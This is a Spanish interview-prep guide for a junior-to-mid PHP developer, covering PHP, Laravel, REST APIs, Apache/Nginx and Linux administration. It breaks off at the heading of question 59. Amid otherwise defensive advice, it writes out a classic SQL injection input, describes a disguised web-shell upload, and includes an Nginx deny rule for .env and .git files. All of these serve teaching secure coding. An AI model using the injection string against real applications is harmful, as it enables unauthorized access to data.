# Guía de preparación: Analista Programador PHP (Junior → Semi Senior, ~3 años)

Basada en el perfil del cargo (PHP + Laravel + Vue/React + JavaScript + REST/JSON + Node.js + PostgreSQL + Git/GitHub + Scrum + QA). Contiene **175 preguntas** y **5 casos de troubleshooting con XAMPP**.

**Cómo leer cada respuesta**
- 🗣️ **En simple:** explicación con analogía, como si se la contaras a alguien no técnico (un gerente, un cliente, un compañero de negocio). Es lo que más valoran en una entrevista: demostrar que *entiendes* y puedes *comunicar*.
- 🔧 **Técnico:** el detalle que se espera de un perfil con 3 años.
- 💡 **Ejemplo:** código, comando o caso real. Intenta reemplazarlo por uno de tu propia experiencia.

**Índice**
1. PHP (1–20) · 2. Laravel y REST (21–36) · 3. Apache y Nginx (37–50) · 4. Linux (51–62) · 5. DNS y dominios (63–70) · 6. Bases de datos (71–88) · 7. Cloud (89–98) · 8. Testing de código (99–108) · 9. JMeter y OWASP ZAP (109–118) · 10. OWASP Top 10 en PHP (119–130) · 11. Frontend (131–140) · 12. Scrum (141–150) · 13. Git y ramas (151–165) · 14. CI/CD con GitHub Actions (166–175) · 15. Casos XAMPP · 16. Consejos

---

## 1. PHP

**1. ¿Qué diferencia hay entre `==` y `===`?**
🗣️ `==` es como aceptar un billete "parecido": si dice 5 o "5", te vale. `===` exige que sea exactamente el mismo billete: mismo valor *y* mismo tipo.
🔧 `==` hace conversión de tipos (type juggling) y produce resultados sorpresivos. `===` compara valor y tipo. En PHP 8 cambió la comparación número/string: `0 == "abc"` pasó de `true` a `false`. Regla práctica: usar `===` siempre, salvo que haya un motivo claro.
💡
```php
var_dump("0" == false);   // true  (¡sorpresa!)
var_dump("0" === false);  // false
var_dump(in_array("abc", [0]));        // PHP 7: true, PHP 8: false
var_dump(in_array("abc", [0], true));  // false siempre (modo estricto)
```
Un bug real típico: `if ($user->role == 0)` aceptando un `null` o `""` por accidente.

**2. ¿Diferencia entre `include`, `require`, `include_once` y `require_once`?**
🗣️ Es como pedir ingredientes para una receta: `require` dice "sin este ingrediente no cocino" (se detiene todo); `include` dice "si no está, sigo igual".
🔧 `require` falla con *fatal error* si el archivo no existe; `include` solo emite un *warning* y continúa. Las variantes `_once` evitan cargar el mismo archivo dos veces (que causaría "cannot redeclare function/class"). En proyectos modernos casi no se usan: lo reemplaza el autoload de Composer.
💡 Usarías `require` para un archivo de configuración crítico y nunca `include` para algo sin lo cual la app es insegura (p. ej. el archivo que valida la sesión: si falla silenciosamente, la página quedaría abierta sin autenticación).

**3. ¿Qué es Composer y el autoload PSR-4?**
🗣️ Composer es como una "tienda de apps" para tu proyecto: dices qué librerías necesitas y él las descarga con la versión correcta. PSR-4 es la regla de "dónde guardar cada archivo" para que PHP lo encuentre solo.
🔧 `composer.json` declara dependencias; `composer.lock` fija las versiones exactas instaladas (todo el equipo y el servidor usan lo mismo). PSR-4 mapea un namespace a una carpeta: la clase `App\Services\Pago` debe estar en `app/Services/Pago.php`. Se configura en `composer.json` y se regenera con `composer dump-autoload`.
💡
```json
"autoload": { "psr-4": { "App\\": "app/" } }
```
Sin autoload tendrías 50 líneas de `require` al inicio de cada archivo.

**4. ¿Diferencia entre `composer install` y `composer update`?**
🗣️ `install` es "instálame exactamente lo que se probó"; `update` es "búscame versiones más nuevas". Uno es reproducir, el otro es actualizar.
🔧 `install` lee el `composer.lock` (si existe) y deja todo idéntico → se usa en CI y producción. `update` resuelve de nuevo según los rangos de `composer.json` (`^10.0`) y reescribe el lock. Nunca ejecutes `update` en producción: podrías traer una versión que nadie probó.
💡 Flujo sano: en tu máquina `composer update paquete/x` → pruebas → commit del lock → en servidor `composer install --no-dev --optimize-autoloader`.

**5. ¿Qué son los namespaces?**
🗣️ Son "apellidos" para las clases. Puede haber dos Juan, pero "Juan Pérez" y "Juan Soto" no se confunden.
🔧 Agrupan clases y evitan colisiones. Se declaran con `namespace App\Models;` y se importan con `use`. Dos librerías pueden tener una clase `Logger` sin pelearse.
💡
```php
use Monolog\Logger;
use App\Support\Logger as MiLogger; // alias para evitar choque
```

**6. Menciona los 4 pilares de la POO con un ejemplo.**
🗣️ Piensa en un cajero automático: no necesitas saber cómo funciona por dentro (abstracción), tus datos están protegidos (encapsulamiento), hay cajeros de distintos bancos que se usan igual (polimorfismo) y todos parten de un diseño base (herencia).
🔧 **Encapsulamiento:** propiedades `private` con métodos para acceder. **Herencia:** una clase hija reutiliza la padre. **Polimorfismo:** distintas clases responden al mismo método. **Abstracción:** exponer lo esencial y ocultar el detalle.
💡
```php
interface PasarelaPago { public function cobrar(int $monto): bool; }
class Webpay implements PasarelaPago { public function cobrar(int $m): bool { /*...*/ return true; } }
class Stripe implements PasarelaPago { public function cobrar(int $m): bool { /*...*/ return true; } }
function pagar(PasarelaPago $p) { return $p->cobrar(10000); } // funciona con cualquiera
```

**7. ¿Diferencia entre clase abstracta e interfaz?**
🗣️ La interfaz es un *contrato* ("para trabajar aquí debes saber hacer A, B y C"). La clase abstracta es una *plantilla a medio hacer* ("ya traigo parte del trabajo hecho, tú completas el resto").
🔧 Interfaz: solo firmas (y constantes); una clase puede implementar varias. Abstracta: puede tener propiedades, constructor y métodos ya implementados; solo se hereda una. Regla: interfaz si defines *qué* se hace; abstracta si además quieres compartir *cómo*.
💡 `Reporte` abstracta con `generarEncabezado()` ya hecho y `generarCuerpo()` abstracto; `ReportePDF` y `ReporteExcel` completan el cuerpo.

**8. ¿Qué son los traits?**
🗣️ Son "paquetes de habilidades" que enchufas a una clase, como darle a varios empleados la misma capacitación sin que sean de la misma familia.
🔧 Reutilización horizontal de código (PHP no tiene herencia múltiple). En Laravel: `use SoftDeletes;` o `use HasFactory;`. Cuidado: abusar de ellos esconde dependencias y complica el testing.
💡
```php
trait RegistraAuditoria { public function auditar(string $accion) { /* guarda log */ } }
class Factura { use RegistraAuditoria; }
class Cliente { use RegistraAuditoria; }
```

**9. ¿Qué hacen `public`, `protected` y `private`?**
🗣️ En una casa: `public` es el living (cualquiera entra), `protected` es la zona familiar (tú y tus hijos), `private` es tu pieza (solo tú).
🔧 Public: desde cualquier lugar. Protected: la clase y sus hijas. Private: solo la clase que lo declara. Principio: exponer lo mínimo necesario.
💡 Una propiedad `private float $saldo` en `CuentaBancaria` evita que otro código haga `$cuenta->saldo = 999999;` sin pasar por `depositar()` que valida.

**10. ¿Qué es `static` y cuándo evitarlo?**
🗣️ Una propiedad normal es de cada persona (su billetera); una `static` es del grupo (la caja común del curso): todos ven la misma.
🔧 Pertenece a la clase, no a la instancia. Es cómodo, pero crea estado global oculto, dificulta mockear y genera bugs difíciles de rastrear. Útil para constantes, factorías o helpers puros.
💡 `Config::get('x')` estático es difícil de probar; inyectar un objeto `$config` en el constructor es mejor.

**11. ¿Qué es la inyección de dependencias?**
🗣️ Un cocinero no debe salir a cultivar sus verduras: se las entregan. Así puedes cambiar de proveedor sin cambiar al cocinero.
🔧 Una clase recibe sus dependencias (por constructor) en vez de crearlas con `new`. Beneficios: desacopla, permite sustituir por mocks en tests y facilita cambiar implementaciones. Laravel lo resuelve con su *service container* leyendo los tipos del constructor.
💡
```php
class PedidoService {
    public function __construct(private PasarelaPago $pago, private Mailer $mailer) {}
}
// Laravel: el container construye PedidoService con las dependencias registradas
```

**12. ¿Qué novedades importantes trajo PHP 8?**
🗣️ Es como cambiar a un auto con menos botones manuales: menos código repetido y más errores detectados a tiempo.
🔧 8.0: argumentos con nombre, union types, `match`, operador nullsafe `?->`, promoción de propiedades en constructor, atributos, JIT, `str_contains`. 8.1: enums, `readonly`, fibers, `never`. 8.2/8.3: clases `readonly`, constantes tipadas.
💡
```php
// antes
$pais = null; if ($u && $u->direccion) { $pais = $u->direccion->pais; }
// PHP 8
$pais = $u?->direccion?->pais;
```

**13. ¿Qué es `match` y en qué se diferencia de `switch`?**
🗣️ `switch` es un conserje distraído que si olvidas el `break` sigue por los siguientes casos. `match` es estricto y siempre te da una respuesta.
🔧 `match` compara con `===`, devuelve un valor, no requiere `break` y lanza `UnhandledMatchError` si nada coincide (falla rápido en vez de seguir en silencio).
💡
```php
$etiqueta = match($estado) { 1 => 'Pendiente', 2 => 'Pagado', default => 'Desconocido' };
```

**14. ¿Qué es `declare(strict_types=1)`?**
🗣️ Es como pedir que el formulario se llene exacto: no aceptan "cinco" donde va el número 5.
🔧 Desactiva la coerción automática de escalares en llamadas a funciones: pasar `"5"` donde se espera `int` lanza `TypeError`. Evita bugs silenciosos. Se declara por archivo, en la primera línea.
💡
```php
declare(strict_types=1);
function sumar(int $a, int $b): int { return $a + $b; }
sumar("5", 3); // TypeError (sin strict_types devolvería 8)
```

**15. ¿Diferencia entre `isset`, `empty` y `is_null`?**
🗣️ `isset`: "¿existe y tiene algo?". `empty`: "¿está vacío o en cero?". `is_null`: "¿es exactamente nada?".
🔧 `isset` → existe y no es null. `empty` → `""`, `0`, `"0"`, `[]`, `null`, `false` son vacío (¡`"0"` también!). `is_null` falla con warning si la variable no existe.
💡 Bug clásico: validar un campo cantidad con `empty($_POST['cantidad'])` rechaza un `0` legítimo. Usa `isset()` o `=== null`.

**16. ¿Cómo funcionan sesiones y cookies?**
🗣️ La cookie es un "ticket de guardarropa" que lleva el cliente; la sesión es el "abrigo" guardado en el servidor. El ticket no dice nada por sí solo, solo permite recuperar el abrigo.
🔧 `session_start()` crea/recupera la sesión: el ID viaja en la cookie `PHPSESSID` y los datos se guardan en el servidor (archivo, Redis, BD). Buenas prácticas: cookies `HttpOnly` (JS no las lee), `Secure` (solo HTTPS), `SameSite`; regenerar ID tras el login (`session_regenerate_id(true)`) para evitar *session fixation*; expirar sesiones inactivas.
💡 Si robas el ticket (cookie) puedes hacerte pasar por el usuario: por eso `HttpOnly` + HTTPS importan.

**17. ¿Cómo manejas errores y excepciones?**
🗣️ Es el plan de contingencia: si algo falla, no quieres que el cliente vea el humo, quieres un aviso amable y que el equipo reciba el detalle.
🔧 `try/catch/finally`, excepciones propias que extienden `Exception`. `Error` y `Exception` implementan `Throwable`. En producción: `display_errors=Off`, `log_errors=On`. Captura excepciones *específicas*, nunca `catch (Exception $e) {}` vacío (tragarse errores).
💡
```php
try { $pago->cobrar($monto); }
catch (SaldoInsuficienteException $e) { return back()->with('error', 'Saldo insuficiente'); }
catch (Throwable $e) { report($e); return response('Error interno', 500); }
```

**18. ¿Qué es PDO y por qué usarlo?**
🗣️ Es un "traductor universal" para hablar con distintas bases de datos y, además, un sobre sellado que impide que el dato del usuario se confunda con una orden SQL.
🔧 Capa de abstracción (MySQL, PostgreSQL, SQLite…). Con sentencias preparadas separa código SQL de datos, previniendo SQL injection. Configurar `PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION`.
💡
```php
$stmt = $pdo->prepare('SELECT * FROM users WHERE email = :email');
$stmt->execute(['email' => $email]);
// MAL: "SELECT * FROM users WHERE email = '$email'"  → con  ' OR '1'='1  entra cualquiera
```

**19. ¿Cómo subes archivos de forma segura?**
🗣️ Como recibir paquetes en una oficina: revisas qué traen, les cambias la etiqueta y los dejas en una bodega donde no pueden "ejecutarse".
🔧 Validar tamaño y tipo *real* con `finfo` (no confiar en extensión ni en `$_FILES['type']`), renombrar con nombre aleatorio, guardar fuera del webroot o en carpeta sin ejecución de PHP, usar `move_uploaded_file`, limitar extensiones, escanear si aplica.
💡 Un atacante sube `foto.php.jpg` o un `.php` disfrazado: si queda ejecutable en `/uploads`, tiene control del servidor (web shell).

**20. ¿Qué es PSR y cuáles conoces?**
🗣️ Son "reglas de convivencia" de la comunidad para que el código de distintos autores sea compatible.
🔧 PSR-1/PSR-12 estilo de código; PSR-4 autoload; PSR-3 interfaz de logger; PSR-7 mensajes HTTP; PSR-11 container. Se verifican con PHP_CodeSniffer o Laravel Pint.
💡 Gracias a PSR-3, puedes cambiar de Monolog a otro logger sin tocar el código que loguea.

---

## 2. Laravel y APIs REST

**21. ¿Qué es MVC y cómo se aplica en Laravel?**
🗣️ En un restaurante: el cliente hace el pedido (Vista), el mesero lo lleva y coordina (Controlador) y la cocina/despensa maneja los ingredientes (Modelo).
🔧 Ruta (`routes/web.php`) → Controlador (recibe, valida, orquesta) → Modelo Eloquent (datos) → Vista Blade o respuesta JSON. Buena práctica: controladores delgados; lógica de negocio en servicios/actions.
💡
```php
Route::get('/pedidos/{pedido}', [PedidoController::class, 'show']);
```

**22. ¿Qué es Eloquent ORM?**
🗣️ Permite tratar las filas de una tabla como objetos, sin escribir SQL a mano; como tener un asistente que traduce tus pedidos al "idioma" de la base de datos.
🔧 Patrón Active Record: cada modelo = una tabla. Relaciones (`hasMany`, `belongsTo`, `belongsToMany`), scopes, accessors/mutators/casts, soft deletes, eventos. Ojo: cómodo, pero puede generar consultas ineficientes.
💡
```php
$pedidos = Pedido::where('estado', 'pagado')->with('cliente')->latest()->take(10)->get();
```

**23. ¿Qué es el problema N+1 y cómo se soluciona?**
🗣️ Es ir al supermercado 100 veces para comprar 100 productos, en vez de una vez con la lista completa.
🔧 Una consulta para obtener N registros y luego una consulta adicional por cada uno para su relación. Solución: *eager loading* con `with()`. Detectar con Debugbar/Telescope o `Model::preventLazyLoading()` en desarrollo.
💡
```php
// N+1: 1 + 100 consultas
foreach (Pedido::all() as $p) { echo $p->cliente->nombre; }
// Solución: 2 consultas
foreach (Pedido::with('cliente')->get() as $p) { echo $p->cliente->nombre; }
```

**24. ¿Qué son migraciones, seeders y factories?**
🗣️ Migraciones: el "historial de planos" de la base de datos, para que todos tengan la misma estructura. Seeders/factories: pueblan datos de ejemplo, como amoblar una casa modelo.
🔧 `php artisan make:migration`, `migrate`, `migrate:rollback`. Cada migración tiene `up()` y `down()`. Se versionan en Git, evitando que cada dev modifique su BD a mano. Factories generan datos falsos para tests.
💡 `User::factory()->count(50)->create();` para tener datos de prueba en segundos.

**25. ¿Qué es un middleware?**
🗣️ Es el guardia de seguridad en la puerta: revisa tu credencial antes de dejarte pasar (y puede revisar al salir).
🔧 Filtro que se ejecuta antes/después de que la petición llegue al controlador: `auth`, `throttle`, `verified`, CORS, logging. Se crea con `php artisan make:middleware` y se asigna a rutas o grupos.
💡
```php
Route::middleware(['auth:sanctum', 'throttle:60,1'])->group(function () { /* rutas protegidas */ });
```

**26. ¿Qué son el Service Container y los Service Providers?**
🗣️ El container es una bodega inteligente que sabe armar cualquier objeto con sus piezas; los providers son el "manual de armado" que dice qué pieza usar.
🔧 El container resuelve dependencias automáticamente por type-hint. Los providers registran *bindings* (`register()`) y arrancan servicios (`boot()`).
💡 `$this->app->bind(PasarelaPago::class, Webpay::class);` → cambiar a Stripe es cambiar una línea.

**27. ¿Cómo validas datos?**
🗣️ Es el control de la entrada de un edificio: nadie pasa con datos incompletos o falsos.
🔧 Form Requests (`make:request`) o `$request->validate()`. Reglas: `required|email|unique:users,email|min:8`. En APIs devuelve `422` con los errores en JSON. Siempre validar en el servidor (la validación del front es solo comodidad).
💡
```php
public function rules() { return ['email' => 'required|email|unique:users', 'edad' => 'integer|min:18']; }
```

**28. ¿Qué es *mass assignment*?**
🗣️ Es como dejar que el cliente rellene el formulario *y también* agregue campos que tú no pusiste, p. ej. "es_admin = 1".
🔧 `Model::create($request->all())` guarda todo lo que llegue. Protección: `$fillable` (lista blanca) o `$guarded`, y usar `$request->validated()` en lugar de `all()`.
💡 Un atacante envía `{"name":"x","is_admin":true}`; si `is_admin` no está en `$fillable`, se ignora.

**29. ¿Qué son Queues y Jobs?**
🗣️ En una panadería, el cajero no hornea: anota el pedido y pasa a atender; el panadero lo prepara aparte. Así el cliente no espera.
🔧 Tareas pesadas (emails, PDFs, integraciones) se encolan y las procesa un *worker* (`php artisan queue:work`) con drivers Redis/database/SQS. Se mantiene vivo con Supervisor. Configurar reintentos (`tries`), `failed_jobs` y `backoff`.
💡 Registro de usuario: respondes "ok" en 200 ms y el email de bienvenida se manda en segundo plano.

**30. ¿Por qué no usar `php artisan serve` en producción?**
🗣️ Es un puesto de feria improvisado para ensayar; en producción necesitas un local con seguridad y capacidad.
🔧 Es el servidor embebido de PHP, monohilo y sin hardening. Producción: Nginx/Apache + PHP-FPM, con *document root* en `public/`.
💡 Si el docroot es la raíz del proyecto, el `.env` queda accesible por URL: filtración de credenciales.

**31. ¿Cómo optimizas Laravel en producción?**
🗣️ Es "dejar el auto listo para la carretera": quitar lo que solo sirve para desarrollo y precalcular lo que se usa siempre.
🔧 `APP_DEBUG=false`; `composer install --no-dev -o`; `php artisan config:cache route:cache view:cache event:cache`; OPcache; cache/sesiones/colas en Redis; índices en BD; eager loading; CDN para estáticos.
💡 Tras `config:cache`, `env()` fuera de los archivos de config devuelve `null`: usa siempre `config('app.x')`. Es un error muy típico en producción.

**32. ¿Qué es REST y sus principios?**
🗣️ Es un "idioma común" para que sistemas se hablen por internet, con convenciones: los sustantivos son los recursos y los verbos HTTP son las acciones.
🔧 Cliente-servidor, *stateless* (cada petición trae todo lo necesario), cacheable, interfaz uniforme, recursos por URI, sistema en capas.
💡 `GET /api/v1/clientes/15/pedidos` = "dame los pedidos del cliente 15". No `GET /obtenerPedidosDelCliente?id=15`.

**33. ¿Qué verbos HTTP y códigos de estado usas?**
🗣️ Verbos = lo que quieres hacer; códigos = la respuesta del servidor ("todo bien", "no existe", "no tienes permiso", "me equivoqué yo").
🔧 GET leer, POST crear, PUT reemplazar, PATCH modificar parcial, DELETE borrar. Códigos: 200 OK, 201 Created, 204 No Content, 400 Bad Request, 401 no autenticado, 403 sin permiso, 404 no existe, 409 conflicto, 422 validación fallida, 429 demasiadas peticiones, 500 error del servidor.
💡 Diferencia 401 vs 403: 401 = "no sé quién eres"; 403 = "sé quién eres, pero no puedes".

**34. ¿Diferencia entre PUT y PATCH? ¿Qué es idempotencia?**
🗣️ PUT = cambiar la hoja completa; PATCH = corregir una línea. Idempotente es como el botón del ascensor: apretarlo 5 veces equivale a apretarlo 1.
🔧 PUT reemplaza el recurso completo, PATCH modifica campos concretos. Idempotentes: GET, PUT, DELETE. POST no (dos POST crean dos recursos).
💡 Un reintento por red lenta de `POST /pagos` podría cobrar dos veces: por eso se usan *idempotency keys*.

**35. ¿Cómo autenticas una API en Laravel?**
🗣️ Entregas una "pulsera" al usuario al iniciar sesión; en cada petición la muestra y el sistema sabe quién es.
🔧 Sanctum (tokens personales y SPA con cookies), Passport (OAuth2 completo) o JWT. El cliente envía `Authorization: Bearer <token>`. Guardar tokens con expiración, revocables, y siempre sobre HTTPS.
💡
```php
$token = $user->createToken('app-movil')->plainTextToken;
```

**36. ¿Qué buenas prácticas sigues al diseñar una API REST? ¿Y SOAP?**
🗣️ Una buena API es como un menú claro: nombres predecibles, mismas reglas siempre y errores que se entienden.
🔧 Recursos en plural, versionado (`/v1`), paginación y filtros, respuestas consistentes con API Resources, códigos HTTP correctos, errores JSON uniformes, rate limiting, documentación OpenAPI/Swagger, HTTPS. **SOAP** (deseable en el perfil): protocolo XML con contrato WSDL, más rígido y verboso, común en sistemas empresariales/bancarios/SAP; en PHP se consume con `SoapClient`. REST es más ligero; SOAP ofrece contratos estrictos.
💡
```php
$cliente = new SoapClient('https://servicio.cl/ws?wsdl');
$resp = $cliente->ConsultarFactura(['folio' => 123]);
```

---

## 3. Apache y Nginx

**37. ¿Diferencia fundamental entre Apache y Nginx?**
🗣️ Apache es un restaurante donde cada cliente tiene un mesero dedicado (flexible, pero consume más personal). Nginx es un mesero muy rápido que atiende muchas mesas a la vez (eficiente, pero con reglas más rígidas).
🔧 Apache: modelo de procesos/hilos (MPM), módulos dinámicos y `.htaccess` por directorio. Nginx: arquitectura asíncrona orientada a eventos, excelente con alta concurrencia y archivos estáticos, sin `.htaccess` (toda la config es central). Muchas empresas usan Nginx delante como proxy y Apache/PHP-FPM detrás.
💡 Si el cliente en hosting compartido necesita `.htaccess` para que funcione su CMS, Apache. Para una API con miles de conexiones, Nginx.

**38. ¿Qué son los MPM de Apache?**
🗣️ Son la "forma de organizar a los meseros": uno por cliente (prefork), o varios meseros que atienden muchas mesas cada uno (worker/event).
🔧 `prefork`: un proceso por petición, requerido por `mod_php` (no thread-safe). `worker`/`event`: hilos, más eficientes, pero requieren PHP-FPM. Ver con `apachectl -V | grep MPM`.
💡 Migrar de `mod_php`+prefork a `event`+PHP-FPM reduce notablemente el uso de RAM bajo carga.

**39. ¿Cómo ejecuta Nginx el código PHP?**
🗣️ Nginx es un recepcionista que no sabe cocinar: le pasa la orden a un cocinero (PHP-FPM) y devuelve el plato al cliente.
🔧 Nginx no interpreta PHP; reenvía la petición por FastCGI a PHP-FPM (socket Unix o TCP 9000) y retorna la respuesta.
💡 `fastcgi_pass unix:/run/php/php8.2-fpm.sock;` Si la versión del socket no coincide con la instalada → 502.

**40. ¿Qué es PHP-FPM?**
🗣️ Un "equipo de cocineros" PHP que esperan órdenes; el gerente (FPM) decide cuántos tener activos según la demanda.
🔧 FastCGI Process Manager: pools de procesos separados del servidor web. Parámetros: `pm` (static/dynamic/ondemand), `pm.max_children`, `pm.start_servers`, `pm.max_requests`. Cálculo aproximado: `max_children = RAM disponible / RAM por proceso PHP`.
💡 Servidor con 2 GB y procesos de ~50 MB → unos 30 hijos máx. Más que eso → swap y todo lento.

**41. Muestra un server block de Nginx para Laravel.**
🗣️ Es la "ficha" que le dice a Nginx: "para este dominio, sirve esta carpeta y los .php pásalos a PHP".
🔧 Clave: `root` apunta a `public/`, y `try_files` envía todo lo que no sea archivo real a `index.php` (front controller).
💡
```nginx
server {
    listen 80;
    server_name ejemplo.cl www.ejemplo.cl;
    root /var/www/app/public;
    index index.php;
    location / { try_files $uri $uri/ /index.php?$query_string; }
    location ~ \.php$ {
        include snippets/fastcgi-php.conf;
        fastcgi_pass unix:/run/php/php8.2-fpm.sock;
    }
    location ~ /\.(?!well-known) { deny all; }  # bloquea .env, .git, .htaccess
}
```

**42. ¿Cómo es un VirtualHost de Apache?**
🗣️ Un edificio con varios locales: el mismo servidor atiende varios sitios, cada uno con su "letrero" (dominio) y su carpeta.
🔧 `ServerName` identifica el dominio; `DocumentRoot` la carpeta; `<Directory>` define permisos. `AllowOverride All` habilita `.htaccess`.
💡
```apache
<VirtualHost *:80>
    ServerName ejemplo.cl
    DocumentRoot /var/www/app/public
    <Directory /var/www/app/public>
        AllowOverride All
        Require all granted
    </Directory>
    ErrorLog ${APACHE_LOG_DIR}/app_error.log
</VirtualHost>
```

**43. ¿Para qué sirven `mod_rewrite` y `.htaccess`?**
🗣️ `mod_rewrite` es un "desvío de tránsito": cuando alguien pide `/productos/15`, internamente lo mandamos a `index.php`. `.htaccess` es la señalética local de cada carpeta.
🔧 `mod_rewrite` reescribe URLs (URLs amigables, front controller). `.htaccess` aplica configuración por directorio, pero Apache lo relee en cada petición (impacta rendimiento); si tienes acceso al vhost, es mejor poner la config allí.
💡 Sin `mod_rewrite`/`AllowOverride All`, en Laravel solo funciona la raíz y todo lo demás da 404.

**44. ¿Cómo habilitas módulos y sitios en Apache (Debian/Ubuntu)?**
🗣️ Como encender interruptores: módulos (funciones) y sitios (locales).
🔧 `a2enmod rewrite headers ssl`, `a2ensite sitio.conf`, `a2dissite`. Siempre validar y recargar: `apachectl configtest && systemctl reload apache2`.
💡 `reload` aplica sin cortar conexiones activas; `restart` las corta.

**45. ¿Cómo validas y recargas Nginx?**
🗣️ Revisas la ortografía antes de publicar.
🔧 `nginx -t` valida sintaxis; `systemctl reload nginx` aplica con cero downtime. Nunca recargar sin `-t`.
💡 Un `;` olvidado derriba el servicio si haces `restart` sin validar.

**46. ¿Qué es un reverse proxy y cómo lo usas con Nginx?**
🗣️ Es la recepción de un edificio: los visitantes hablan con ella, y ella contacta internamente a la oficina correcta sin que el visitante sepa dónde está.
🔧 Nginx recibe las peticiones y las reenvía a otro backend (Node.js, otra app). También hace balanceo, caché y terminación TLS. Enviar cabeceras `Host`, `X-Forwarded-For`, `X-Forwarded-Proto`.
💡
```nginx
location /api/ {
    proxy_pass http://127.0.0.1:3000;
    proxy_set_header Host $host;
    proxy_set_header X-Real-IP $remote_addr;
}
```
Útil para exponer una API Node en el puerto 443 junto a un sitio Laravel.

**47. ¿Cómo configuras HTTPS con Let's Encrypt?**
🗣️ El certificado es el "carnet de identidad" del sitio, emitido por una entidad que verifica que el dominio es realmente tuyo; el candado del navegador significa que el tráfico va cifrado.
🔧 `apt install certbot python3-certbot-nginx` → `certbot --nginx -d ejemplo.cl -d www.ejemplo.cl`. Requiere que el DNS apunte al servidor y puertos 80/443 abiertos. Renueva solo cada 60-90 días (timer systemd). Probar: `certbot renew --dry-run`.
💡 Si renovación falla: suele ser puerto 80 bloqueado o el dominio apuntando a otra IP.

**48. ¿Cómo redirigir HTTP a HTTPS?**
🗣️ Un cartel que dice "esta entrada es por la puerta segura".
🔧 Nginx: `server { listen 80; return 301 https://$host$request_uri; }`. Apache: `Redirect permanent / https://ejemplo.cl/` o `RewriteRule`. Complementar con cabecera HSTS.
💡 Usar 301 (permanente) para SEO; 302 solo en redirecciones temporales.

**49. ¿Cómo habilitas compresión y caché de estáticos?**
🗣️ Comprimir es enviar el archivo "empacado al vacío" y caché es decirle al navegador "no vuelvas a pedirme esto por 30 días".
🔧 `gzip on;` con tipos (css, js, json) y `expires 30d` + `Cache-Control: public` para assets versionados (`app.3f2a.js`).
💡
```nginx
gzip on; gzip_types text/css application/javascript application/json;
location ~* \.(css|js|png|jpg|svg|woff2)$ { expires 30d; add_header Cache-Control "public"; }
```

**50. Recibes un 502 Bad Gateway en Nginx. ¿Cómo diagnosticas?**
🗣️ Nginx (recepcionista) dice: "llamé al cocinero y no contestó". Hay que ver si el cocinero está, si hay buena línea y si no está desbordado.
🔧 Orden: (1) `tail -f /var/log/nginx/error.log`; (2) `systemctl status php8.2-fpm`; (3) el socket/puerto de `fastcgi_pass` coincide con `listen` en el pool de FPM; (4) permisos del socket (`listen.owner/group = www-data`); (5) ¿se agotó `pm.max_children`? (log de FPM: "server reached pm.max_children"); (6) crash por memoria (`dmesg | grep -i oom`). **504** = timeout: ajustar `fastcgi_read_timeout`/`max_execution_time` o, mejor, optimizar la consulta lenta.
💡 Caso típico: tras `apt upgrade` PHP pasó de 8.1 a 8.2 y el socket `php8.1-fpm.sock` ya no existe → 502.

---

## 4. Linux

**51. ¿Cómo instalas un stack LEMP en Ubuntu?**
🗣️ Es armar el "kit completo" del servidor web: sistema (Linux), servidor web (Nginx), base de datos (MySQL) y lenguaje (PHP).
🔧
```bash
sudo apt update && sudo apt upgrade -y
sudo apt install nginx mysql-server php-fpm php-mysql php-pgsql php-mbstring php-xml php-curl php-zip unzip
sudo systemctl enable --now nginx php8.2-fpm
sudo mysql_secure_installation
```
LAMP = `apache2` + `libapache2-mod-php`. Después: crear vhost, usuario de BD, firewall y TLS.
💡 Verifica con `php -v`, `nginx -t`, `systemctl status`.

**52. ¿Cómo gestionas servicios con systemd?**
🗣️ Es el "administrador de turnos": enciende, apaga y reinicia servicios, y decide cuáles arrancan al prender el servidor.
🔧 `systemctl status|start|stop|restart|reload|enable|disable nginx`; logs: `journalctl -u nginx -f`; ver fallos: `systemctl --failed`.
💡 `enable` = arranca al boot; `start` = ahora. Son cosas distintas (olvidar `enable` = servicio caído tras reiniciar la VM).

**53. ¿Cómo funcionan los permisos? ¿Qué es `chmod 755`?**
🗣️ Son llaves y niveles de acceso: el dueño de la casa, su familia (grupo) y los visitantes (otros), cada uno con permiso de leer, escribir o ejecutar.
🔧 r=4, w=2, x=1; se suman por categoría (dueño/grupo/otros). 755 = dueño rwx, grupo r-x, otros r-x. Estándar web: archivos 644, directorios 755. **Nunca 777** (cualquiera puede modificar).
💡 `chmod 777` "para que funcione" es el parche clásico que termina en un sitio hackeado: se arregla con el dueño/grupo correcto, no abriendo a todos.

**54. ¿Qué permisos necesita Laravel?**
🗣️ La app debe poder "escribir en su cuaderno" (logs, caché, sesiones), pero no reescribir su propio código.
🔧 `storage/` y `bootstrap/cache/` escribibles por el usuario de PHP-FPM (`www-data`). El código lo posee el usuario de deploy.
💡
```bash
sudo chown -R deploy:www-data /var/www/app
sudo find storage bootstrap/cache -type d -exec chmod 775 {} \;
```
Síntoma de fallo: *"Permission denied ... storage/logs/laravel.log"* o pantalla 500 sin explicación.

**55. ¿Cómo ves logs en tiempo real?**
🗣️ Es la "caja negra" del servidor: ahí está lo que realmente pasó.
🔧 `tail -f /var/log/nginx/error.log`, `journalctl -f`, `tail -f storage/logs/laravel.log`; filtrar `grep -i "error" archivo.log`; `less +F`.
💡 Haces la petición que falla mientras tienes `tail -f` abierto: la línea nueva suele ser la causa.

**56. ¿Qué hacen `ps`, `top/htop`, `df -h`, `free -m`, `du -sh`?**
🗣️ Son el "tablero del auto": cuántos procesos, cuánta memoria, cuánto disco.
🔧 `ps aux` lista procesos; `top/htop` CPU y RAM en vivo; `df -h` espacio por partición; `free -m` memoria; `du -sh * | sort -h` tamaño por carpeta.
💡 Sitio caído con "No space left on device": `df -h` y luego `du` hallan los logs gigantes; `df -i` si faltan *inodes*.

**57. ¿Cómo ves qué proceso usa un puerto?**
🗣️ Es preguntar "¿quién está ocupando esta puerta?".
🔧 `ss -tulpn | grep :80` o `lsof -i :80`; luego `kill <PID>` o detener el servicio.
💡 Nginx no arranca con "address already in use": probablemente Apache sigue escuchando en el 80.

**58. ¿Cómo configuras un firewall básico?**
🗣️ Es cerrar todas las puertas del edificio salvo las que los visitantes necesitan.
🔧 UFW: `ufw default deny incoming`, `ufw allow OpenSSH`, `ufw allow 'Nginx Full'`, `ufw enable`. Principio: solo 22, 80 y 443; la BD (3306/5432) **no** se expone a internet (acceso por localhost o red privada).
💡 Ojo: en la nube hay un segundo firewall (NSG de Azure / Cloud Firewall de Linode); ambos deben permitir el tráfico.

**59. ¿Cómo aseguras SSH?**
